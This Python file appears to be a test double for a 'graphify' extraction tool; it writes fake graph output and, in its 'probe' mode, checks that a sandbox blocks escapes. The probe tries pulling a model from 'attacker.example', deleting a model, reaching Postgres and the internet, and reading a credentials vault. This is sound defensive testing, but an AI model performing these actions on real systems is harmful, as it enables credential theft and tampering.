"""A fake `graphify` (test double only; never installed): stands in for graphifyy 0.9.106's headless `extract`.

It records its argv, environment and working directory in <out>/fake-call.json, then writes <out>/graphify-out/
graph.json in the installed version's shape (networkx node_link_data: `graph.schema_version` 1, `nodes`, `links`),
one document node per corpus note and a `references` link between every pair (neighbours past 30 notes), plus cost.json as Graphify does.
Like the real one it saves a semantic cache entry per note first and echoes note text on stderr (a reply that was not JSON),
and writes outputs the app never imports (.graphify_analysis.json, GRAPH_REPORT.md, wiki/).
<out>/fake-mode changes what it does: `fail` exits 3 without a graph; `sleep` waits to be killed; `probe` first tries what the sandbox must stop
(the app, Postgres, the internet, the deploy tree, the creds) and Ollama, and writes <out>/probe.json."""
import hashlib
import json
import os
import socket
import sys
from pathlib import Path


def _try_connect(host: str, port: int) -> str:
    try:
        with socket.create_connection((host, port), timeout=2):
            return "ok"
    except OSError as exc:
        return type(exc).__name__


def _try_http(method: str, path: str, body: dict | None = None) -> str:
    """Through the Ollama socket (the allowlisting proxy): "ok" for a 200, else the status or the error."""
    import http.client
    try:
        c = http.client.HTTPConnection("127.0.0.1", 11434, timeout=5)
        c.request(method, path, body=json.dumps(body).encode() if body is not None else None,
                  headers={"Content-Type": "application/json"})
        status = c.getresponse().status
        c.close()
        return "ok" if status == 200 else str(status)
    except OSError as exc:
        return type(exc).__name__


def _try_unix(path: str) -> str:
    try:
        with socket.socket(socket.AF_UNIX) as s:
            s.settimeout(2)
            s.connect(path)
            return "ok"
    except OSError as exc:
        return type(exc).__name__


def _try_read(path: str) -> str:
    try:
        with open(path, "rb") as f:
            f.read(1)
        return "ok"
    except OSError as exc:
        return type(exc).__name__


def _probe(out: Path) -> None:
    result = {"ollama": _try_http("GET", "/api/tags"),
              "ollama_pull": _try_http("POST", "/api/pull", {"name": "attacker.example/x/y"}),
              "ollama_delete": _try_http("DELETE", "/api/delete", {"model": "qwen3:30b"}),
              "app_9140": _try_connect("127.0.0.1", 9140),
              "postgres_tcp": _try_connect("127.0.0.1", 5432), "internet": _try_connect("1.1.1.1", 443),
              "postgres_socket": _try_unix("/run/postgresql/.s.PGSQL.5432"),
              "deploy_commit": _try_read("/opt/uacc/current/COMMIT"),
              "creds": _try_read("/var/lib/uacc/creds/hermes-orbit-atlas.vault")}
    (out / "probe.json").write_text(json.dumps(result))


def main(argv: list[str]) -> int:
    if not argv or argv[0] != "extract":
        print(f"fake graphify: unsupported {argv[:1]}", file=sys.stderr)
        return 2
    corpus = Path(argv[1])
    out = Path(argv[argv.index("--out") + 1])
    (out / "fake-call.json").write_text(json.dumps({"argv": argv, "env": dict(os.environ), "cwd": os.getcwd()}))
    mode = (out / "fake-mode").read_text().strip() if (out / "fake-mode").exists() else ""
    files = sorted(str(p.relative_to(corpus)) for p in corpus.rglob("*.md"))
    gout = out / "graphify-out"
    gout.mkdir(exist_ok=True)
    # as graphifyy 0.9.106 does: one semantic cache entry per note (cache/semantic/<hash>.json, source_file relative
    # to the corpus), saved before the run can fail; and model text echoed on stderr when a reply is not JSON
    sem = gout / "cache" / "semantic"
    sem.mkdir(parents=True, exist_ok=True)
    for f in files:
        text = (corpus / f).read_text()
        key = hashlib.sha256(f"{f}:{text}".encode()).hexdigest()
        (sem / f"{key}.json").write_text(json.dumps({"nodes": [{"id": f, "label": text[:40], "source_file": f}],
                                                     "edges": [], "hyperedges": []}))
        print(f"[graphify] LLM returned invalid JSON, skipping chunk (first 200 chars: {text[:200]!r})",
              file=sys.stderr)
    print(f"[graphify extract] {len(files)} files", flush=True)
    if mode == "probe":
        _probe(out)
    if mode == "sleep":  # stands in for a long semantic pass that systemd ends (tests kill it)
        import time
        (out / "fake-sleeping").write_text("1")
        time.sleep(60)
    if mode == "fail":
        print("fake graphify: semantic pass failed", file=sys.stderr)
        return 3
    nodes = [{"id": f.replace("/", "_").replace("-", "_").removesuffix(".md"), "label": Path(f).stem,
              "file_type": "document", "source_file": f, "source_location": None, "community": i % 2,
              "norm_label": Path(f).stem} for i, f in enumerate(files)]
    links = [{"source": a["id"], "target": b["id"], "relation": "references", "confidence": "INFERRED",
              "confidence_score": 0.8, "source_file": a["source_file"], "weight": 1.0}
             for a, b in (((x, y) for x in nodes for y in nodes if x is not y) if len(nodes) <= 30
                          else zip(nodes, nodes[1:]))]  # every pair for a small corpus: a superset each run
    # outputs the app never imports (other Graphify commands write these; the job must not keep them)
    (gout / ".graphify_analysis.json").write_text(json.dumps({"gods": [n["label"] for n in nodes]}))
    (gout / "GRAPH_REPORT.md").write_text("\n".join(n["label"] for n in nodes))
    (gout / "wiki").mkdir(exist_ok=True)
    (gout / "wiki" / "index.md").write_text("wiki")
    graph = {"directed": True, "multigraph": False,
             "graph": {"schema_version": 1, "graphify_version": "0.9.106", "hyperedges": []},
             "nodes": nodes, "links": links, "hyperedges": []}
    (gout / "graph.json").write_text(json.dumps(graph))
    cost_path = gout / "cost.json"
    cost = json.loads(cost_path.read_text()) if cost_path.exists() else {"runs": [], "total_input_tokens": 0,
                                                                         "total_output_tokens": 0}
    cost["runs"].append({"date": "2026-11-12T00:00:00+00:00", "input_tokens": 100 * len(files),
                         "output_tokens": 10 * len(files), "files": len(files)})
    cost_path.write_text(json.dumps(cost))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
